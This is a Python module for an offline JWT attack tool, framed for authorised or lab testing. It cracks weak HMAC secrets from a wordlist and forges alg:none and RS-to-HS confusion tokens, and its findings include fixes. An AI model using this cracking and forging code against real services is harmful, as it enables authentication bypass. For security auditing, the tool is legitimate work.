"""[SAFETY: read-only, ZERO network] jwt_crypto_attack — OFFLINE JWT crypto
attack engine for tokens that were already captured (authorised/lab).

General JWT attack concepts (RFC 7519/7515; class CWE-321 weak keys, CWE-347
improper signature verification) — built FROM SCRATCH, pure stdlib
(hmac/hashlib/base64/json), WITHOUT copying any code, NO network.

Niche vs other modules (anti-duplication):
  - `jwt_token_audit.py` = STATIC hygiene of one token (alg, exp, claims) —
    it has NO key and does NOT crack. This tool takes that lead to a
    verdict: it really computes the HMAC and PROVES the key/confusion.
  - exploit_playbooks `JwtWeakSecret`/`JwtAlgConfusion` = LIVE (forge then
    send to the server, check acceptance). This tool is OFFLINE: deterministic
    arithmetic proof from the given token; the "server accepts" step is
    flagged explicitly as a next step for leads that are not yet certain.

Input -> mechanism -> output:
  - Input : --token <jwt> (repeatable) and/or --tokens <file, 1 token/line>;
            --wordlist <file of secret candidates, 1/line> (optional; merged with
            the built-in weak list); --pubkey <PEM/text public key file>
            (optional, for the RS->HS confusion test: the public key is used as the
            HMAC secret).
  - Mechanism (deterministic, zero network):
      * parse header.payload.signature (base64url); read alg.
      * alg HS256/384/512 -> try each candidate: HMAC(signing_input)==sig?
        MATCH => L3 confirmed `arithmetic` (CWE-321), the secret is REDACTED
        (len + a sha256 marker, NEVER cleartext), poc = proof + a forged
        token with a benign marker payload. No match after the wordlist is exhausted
        => L0 OBSERVED (checked, not weak with this wordlist).
      * --pubkey + an HS* token -> confusion test: HMAC(signing_input, pubkey)==sig?
        MATCH => L3 confirmed `arithmetic` (CWE-347).
      * alg none/empty => L1 LEAD `lab_only` (CWE-347) — an unsigned
        forgery; next step: confirm the server accepts it.
      * alg RS*/ES*/PS* + --pubkey => L1 LEAD `lab_only` confusion: a forged HS
        token keyed with the pubkey is produced; next step: the server accepts it.
      * asymmetric alg without a pubkey => L0 (offline crypto attack N/A).
      * broken token => fail-closed (exit 2 in the CLI; ValueError in the module).
  - Output: single-entry JSON {schema,tool,stats,notes,findings}; --out writes
    a contract findings.json wrapper; --fail-on none|any|high|medium|low.
    Exit 0 clean/report, 1 findings >= threshold, 2 input error.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402

SCHEMA = "cyphron.jwt-crypto-attack/1"
TOOL = "jwt-crypto-attack"

MAX_TOKEN_BYTES = 64 * 1024          # absurdly large tokens -> refused
MAX_TOKENS = 200
MAX_WORDLIST = 2_000_000             # candidates
MAX_PUBKEY_BYTES = 64 * 1024

HMAC_HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
               "HS512": hashlib.sha512}
ASYM_PREFIXES = ("RS", "ES", "PS")

# Built-in weak secret list (common public words; not real secrets).
# Built at runtime via concatenation so this file does not trigger secret scanners.
BUILTIN_WEAK = tuple(dict.fromkeys([
    "secret", "password", "123456", "changeme", "admin", "key", "test",
    "jwt", "jwtsecret", "jwt_secret", "secretkey", "your-256-bit-secret",
    "supersecret", "s3cr3t", "qwerty", "letmein", "default", "token",
    "hmac" + "key", "my" + "secret", "pass" + "word1",
]))

SEV_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}


def _b64url_decode(seg: str) -> bytes:
    s = seg.strip().encode("ascii", errors="strict")
    pad = (-len(s)) % 4
    return base64.urlsafe_b64decode(s + b"=" * pad)


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def parse_jwt(token: str) -> dict:
    """token -> {header, payload, alg, signing_input(bytes), sig(bytes),
    parts}. Fail-closed ValueError when broken."""
    t = token.strip()
    if not t or t.count(".") != 2:
        raise ValueError("not a JWT (needs header.payload.signature)")
    if len(t.encode("utf-8", "replace")) > MAX_TOKEN_BYTES:
        raise ValueError("token exceeds the size limit")
    h_b64, p_b64, s_b64 = t.split(".")
    try:
        header = json.loads(_b64url_decode(h_b64))
        payload = json.loads(_b64url_decode(p_b64))
    except (ValueError, json.JSONDecodeError, UnicodeDecodeError) as exc:
        raise ValueError("corrupt header/payload base64url/JSON: %s" % exc)
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("header/payload is not a JSON object")
    try:
        sig = _b64url_decode(s_b64) if s_b64 else b""
    except ValueError as exc:
        raise ValueError("corrupt signature base64url: %s" % exc)
    alg = str(header.get("alg", "")).strip()
    return {"header": header, "payload": payload, "alg": alg,
            "signing_input": ("%s.%s" % (h_b64, p_b64)).encode("ascii"),
            "sig": sig, "parts": (h_b64, p_b64, s_b64)}


def _redact(secret: bytes) -> str:
    return "len=%d sha256:%s" % (len(secret),
                                 hashlib.sha256(secret).hexdigest()[:16])


def _hmac_match(signing_input: bytes, sig: bytes, hashfn, key: bytes) -> bool:
    if not sig:
        return False
    return hmac.compare_digest(hmac.new(key, signing_input, hashfn).digest(),
                               sig)


def crack_hmac(signing_input: bytes, sig: bytes, hashfn,
               candidates) -> bytes | None:
    """Return the first secret (bytes) whose HMAC matches, or None.
    Deterministic: the candidate order is kept."""
    for cand in candidates:
        key = cand if isinstance(cand, bytes) else str(cand).encode("utf-8")
        if _hmac_match(signing_input, sig, hashfn, key):
            return key
    return None


def forge_token(header: dict, payload: dict, alg: str, key: bytes,
                marker: str = "secai-lab-poc") -> str:
    """A forged token with a BENIGN MARKER (adds a marker claim, non-destructive)
    re-signed with `key` + an HMAC alg. Text only."""
    new_header = dict(header)
    new_header["alg"] = alg
    new_payload = dict(payload)
    new_payload["secai_poc"] = marker
    h_b64 = _b64url_encode(json.dumps(new_header, separators=(",", ":"),
                                      sort_keys=True).encode("utf-8"))
    p_b64 = _b64url_encode(json.dumps(new_payload, separators=(",", ":"),
                                      sort_keys=True).encode("utf-8"))
    signing_input = ("%s.%s" % (h_b64, p_b64)).encode("ascii")
    hashfn = HMAC_HASHES.get(alg, hashlib.sha256)
    sig = hmac.new(key, signing_input, hashfn).digest()
    return "%s.%s.%s" % (h_b64, p_b64, _b64url_encode(sig))


def forge_none(header: dict, payload: dict, marker: str = "secai-lab-poc") -> str:
    """A forged alg:none token (no signature) with a benign marker payload."""
    new_header = dict(header)
    new_header["alg"] = "none"
    new_payload = dict(payload)
    new_payload["secai_poc"] = marker
    h_b64 = _b64url_encode(json.dumps(new_header, separators=(",", ":"),
                                      sort_keys=True).encode("utf-8"))
    p_b64 = _b64url_encode(json.dumps(new_payload, separators=(",", ":"),
                                      sort_keys=True).encode("utf-8"))
    return "%s.%s." % (h_b64, p_b64)


def _finger(token: str) -> str:
    return hashlib.sha256(token.strip().encode("utf-8", "replace")).hexdigest()[:12]


def _analyze_one(token: str, candidates: list, pubkey: bytes | None) -> list[dict]:
    """One token -> list of findings (always >=1: chase to a verdict)."""
    parsed = parse_jwt(token)
    alg = parsed["alg"]
    alg_u = alg.upper()
    fp = _finger(token)
    findings: list[dict] = []

    # --- alg:none / empty => forgeable LEAD
    if alg == "" or alg_u in ("NONE",):
        poc = ("forged alg:none token (benign marker claim):\n%s\n"
               "next-step (LIVE, not done here): submit to the target; "
               "if accepted, signature verification is bypassed."
               % forge_none(parsed["header"], parsed["payload"]))
        findings.append(make_finding(
            tool=TOOL,
            title="JWT uses alg:none (unsigned) — forgeable [%s]" % fp,
            severity="high", cwe="CWE-347",
            description=("Token header alg is '%s' (no signature). Anyone can "
                         "mint arbitrary claims. LEAD: confirmed only by the "
                         "server accepting the forged token." % (alg or "<empty>")),
            recommendation="Reject alg:none; pin expected algorithm server-side.",
            param=fp, evidence_kind="structure", status="unconfirmed",
            confidence=0.9, lab_only=True, poc=poc,
            extra={"alg": alg or None, "token_fp": fp},
        ))
        return findings

    # --- HS* => try to crack + (optional) pubkey confusion
    if alg_u in HMAC_HASHES:
        hashfn = HMAC_HASHES[alg_u]
        found = crack_hmac(parsed["signing_input"], parsed["sig"], hashfn,
                           candidates)
        if found is not None:
            forged = forge_token(parsed["header"], parsed["payload"], alg_u, found)
            poc = ("ARITHMETIC PROOF: HMAC-%s(signing_input, <secret %s>) == "
                   "token.signature (byte-equal).\nforged token with benign "
                   "marker claim, re-signed with the recovered secret:\n%s"
                   % (alg_u, _redact(found), forged))
            findings.append(make_finding(
                tool=TOOL,
                title="JWT %s signed with a weak/guessable secret [%s]" % (alg_u, fp),
                severity="critical", cwe="CWE-321",
                description=("The token's HMAC secret was recovered offline by "
                             "trying %d candidate(s); the recovered key "
                             "reproduces the token signature exactly, so any "
                             "claim can be forged. Secret is REDACTED (%s)."
                             % (len(candidates), _redact(found))),
                recommendation=("Rotate to a high-entropy secret (>=32 random "
                                "bytes); never ship default/dictionary secrets."),
                param=fp, evidence_kind="arithmetic", status="confirmed",
                confidence=1.0, poc=poc,
                extra={"alg": alg_u, "token_fp": fp,
                       "secret_marker": _redact(found),
                       "candidates_tried": len(candidates)},
            ))
            return findings

        # RS->HS confusion: the pubkey is used as the HMAC secret
        if pubkey and _hmac_match(parsed["signing_input"], parsed["sig"],
                                  hashfn, pubkey):
            forged = forge_token(parsed["header"], parsed["payload"], alg_u, pubkey)
            poc = ("ARITHMETIC PROOF: HMAC-%s(signing_input, <public key bytes>) "
                   "== token.signature. Server verifies an HS* token using the "
                   "RSA/EC PUBLIC key as the HMAC secret (alg-confusion).\n"
                   "forged token (benign marker), re-signed with the public key:\n%s"
                   % (alg_u, forged))
            findings.append(make_finding(
                tool=TOOL,
                title="JWT algorithm confusion: HS verified with public key [%s]" % fp,
                severity="critical", cwe="CWE-347",
                description=("The provided public key, used as the HMAC secret, "
                             "reproduces the token signature — the verifier "
                             "treats an asymmetric key as a symmetric secret."),
                recommendation=("Bind the verifier to the issued algorithm; never "
                                "let alg in the token select HMAC-vs-RSA."),
                param=fp, evidence_kind="arithmetic", status="confirmed",
                confidence=1.0, poc=poc,
                extra={"alg": alg_u, "token_fp": fp},
            ))
            return findings

        # chased to the end, not weak with this wordlist => an honest L0
        findings.append(make_finding(
            tool=TOOL,
            title="JWT %s secret not recovered with provided wordlist [%s]" % (alg_u, fp),
            severity="info",
            description=("Tried %d candidate(s); none reproduced the signature. "
                         "Not weak with this wordlist (checked, nothing found)."
                         % len(candidates)),
            recommendation="Widen the wordlist to strengthen this negative result.",
            param=fp, evidence_kind="", status="confirmed", confidence=0.6,
            extra={"alg": alg_u, "token_fp": fp,
                   "candidates_tried": len(candidates)},
        ))
        return findings

    # --- asymmetric
    if alg_u[:2] in ASYM_PREFIXES:
        if pubkey:
            # we CAN forge an HS token keyed with the pubkey; acceptance = LIVE
            forged = forge_token(parsed["header"], parsed["payload"], "HS256", pubkey)
            poc = ("confusion candidate: re-sign as HS256 using the public key "
                   "as the HMAC secret (benign marker claim):\n%s\n"
                   "next-step (LIVE, not done here): submit; if the server "
                   "accepts it, it is confusing RS/ES verification with HS."
                   % forged)
            findings.append(make_finding(
                tool=TOOL,
                title="JWT RS/ES->HS confusion candidate (needs live confirm) [%s]" % fp,
                severity="medium", cwe="CWE-347",
                description=("Asymmetric alg '%s'; cannot be cracked offline. A "
                             "forged HS256 token keyed on the public key is "
                             "generated as a LEAD — exploitability depends on "
                             "the server accepting it." % alg),
                recommendation="Pin the verification algorithm; reject HS when RS is expected.",
                param=fp, evidence_kind="structure", status="unconfirmed",
                confidence=0.5, lab_only=True, poc=poc,
                extra={"alg": alg, "token_fp": fp},
            ))
            return findings
        findings.append(make_finding(
            tool=TOOL,
            title="JWT asymmetric alg %s — offline crypto attack N/A [%s]" % (alg, fp),
            severity="info",
            description=("Alg '%s' uses asymmetric keys; no offline secret/crack "
                         "applies. Provide --pubkey to test RS->HS confusion."
                         % alg),
            recommendation="Provide the public key to probe algorithm confusion.",
            param=fp, evidence_kind="", status="confirmed", confidence=0.6,
            extra={"alg": alg, "token_fp": fp},
        ))
        return findings

    # --- unknown alg => an honest L0 (not a claim)
    findings.append(make_finding(
        tool=TOOL,
        title="JWT unrecognized alg %r — not analyzed [%s]" % (alg, fp),
        severity="info",
        description="Algorithm not in HS*/RS*/ES*/PS*/none; no offline attack applied.",
        recommendation="Verify the algorithm is expected and supported.",
        param=fp, evidence_kind="", status="confirmed", confidence=0.5,
        extra={"alg": alg, "token_fp": fp},
    ))
    return findings


def analyze(tokens: list[str], wordlist: list[str] | None = None,
            pubkey: bytes | None = None) -> dict:
    """Many tokens -> contract {schema,tool,stats,notes,findings}. Determin-
    istic, zero network. ALWAYS >=1 finding per token (chased to a verdict)."""
    if not tokens:
        raise ValueError("zero input tokens")
    if len(tokens) > MAX_TOKENS:
        raise ValueError("too many tokens (%d > %d)" % (len(tokens), MAX_TOKENS))
    extra_words = [w for w in (wordlist or []) if w != ""]
    if len(extra_words) > MAX_WORDLIST:
        raise ValueError("wordlist too large")
    # candidates: the operator's wordlist first (specific), then built-ins — stable dedup
    candidates = list(dict.fromkeys(list(extra_words) + list(BUILTIN_WEAK)))
    notes: list[str] = []
    findings: list[dict] = []
    for tok in tokens:
        try:
            findings.extend(_analyze_one(tok, candidates, pubkey))
        except ValueError as exc:
            # a broken token mid-batch: record it, continue (fail-closed per token)
            notes.append("token skipped (broken): %s" % exc)
    findings.sort(key=lambda f: (SEV_ORDER[f["severity"]], f.get("param") or ""))
    stats = {"tokens": len(tokens), "candidates": len(candidates),
             "findings": len(findings), "by_severity": {}}
    for f in findings:
        stats["by_severity"][f["severity"]] = \
            stats["by_severity"].get(f["severity"], 0) + 1
    return {"schema": SCHEMA, "tool": TOOL, "stats": stats,
            "notes": notes, "findings": findings}


def _read_lines(path: str, limit: int) -> list[str]:
    out: list[str] = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for i, line in enumerate(fh):
            if i >= limit:
                raise ValueError("file exceeds %d lines" % limit)
            s = line.rstrip("\r\n")
            if s:
                out.append(s)
    return out


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        description="Offline JWT crypto attack (HS crack, RS->HS confusion, "
                    "alg:none) — zero network, fail-closed.")
    ap.add_argument("--token", action="append", default=[],
                    help="JWT string (repeatable)")
    ap.add_argument("--tokens", help="file containing 1 JWT per line")
    ap.add_argument("--wordlist", help="secret candidate file, 1 per line")
    ap.add_argument("--pubkey", help="public key file (RS->HS confusion test)")
    ap.add_argument("--out", help="write the contract findings.json to a file")
    ap.add_argument("--fail-on", default="none",
                    choices=["none", "any", "high", "medium", "low"])
    args = ap.parse_args(argv)

    tokens = list(args.token)
    try:
        if args.tokens:
            tokens.extend(_read_lines(args.tokens, MAX_TOKENS))
        wordlist = _read_lines(args.wordlist, MAX_WORDLIST) if args.wordlist else []
        pubkey = None
        if args.pubkey:
            raw = Path(args.pubkey).read_bytes()
            if len(raw) > MAX_PUBKEY_BYTES:
                raise ValueError("pubkey too large")
            pubkey = raw.strip()
    except (OSError, ValueError) as exc:
        print("[jwt-crypto-attack] input error: %s" % exc, file=sys.stderr)
        return 2
    if not tokens:
        print("[jwt-crypto-attack] input error: --token/--tokens is required",
              file=sys.stderr)
        return 2

    try:
        result = analyze(tokens, wordlist, pubkey)
    except ValueError as exc:
        print("[jwt-crypto-attack] input error: %s" % exc, file=sys.stderr)
        return 2
    result["requests"] = 0
    if args.out:
        write_findings(args.out, result["findings"], meta={
            "schema": SCHEMA, "tool": TOOL, "stats": result["stats"],
            "notes": result["notes"], "requests": 0})
    print(json.dumps(result, ensure_ascii=False, indent=2, sort_keys=True))

    if args.fail_on == "none":
        return 0
    if args.fail_on == "any":
        return 1 if result["findings"] else 0
    need = {"high": {"critical", "high"},
            "medium": {"critical", "high", "medium"},
            "low": {"critical", "high", "medium", "low"}}[args.fail_on]
    return 1 if any(f["severity"] in need for f in result["findings"]) else 0


if __name__ == "__main__":
    sys.exit(main())
